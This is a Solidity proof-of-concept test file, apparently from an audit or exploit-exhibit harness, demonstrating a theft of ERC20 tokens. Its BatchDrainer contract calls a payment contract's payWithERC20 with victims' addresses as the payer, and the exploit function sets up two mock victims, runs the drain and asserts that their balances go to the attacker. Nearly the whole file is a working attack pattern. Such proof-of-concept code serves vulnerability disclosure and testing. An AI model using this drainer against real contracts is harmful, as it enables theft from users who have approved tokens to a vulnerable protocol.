// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IPayment_580_L05_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract BatchDrainer_580_L05_r1 {
    function drain(address payment, address token, address[] calldata victims, uint256 amount) external {
        for (uint256 i = 0; i < victims.length; i++) {
            IPayment_580_L05_r1(payment).payWithERC20(token, amount, victims[i], address(this));
        }
    }
}

contract Exploit_580_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim1 = address(0xB0B1);
        address victim2 = address(0xB0B2);
        uint256 amount = 100e18;

        mockToken.mint(victim1, amount);
        mockToken.mint(victim2, amount);

        _victim(victim1);
        _victim(victim2);
        _measureToken(address(mockToken));

        vm.prank(victim1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), amount);

        BatchDrainer_580_L05_r1 drainer = new BatchDrainer_580_L05_r1();
        _attacker(address(drainer));
        _protocol(address(blueprint));

        address[] memory victims = new address[](2);
        victims[0] = victim1;
        victims[1] = victim2;

        drainer.drain(address(blueprint), address(mockToken), victims, amount);

        assertEq(mockToken.balanceOf(victim1), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(victim2), 0, "victim2 not drained");
        assertEq(mockToken.balanceOf(address(drainer)), amount * 2, "attacker did not gain");
    }
}
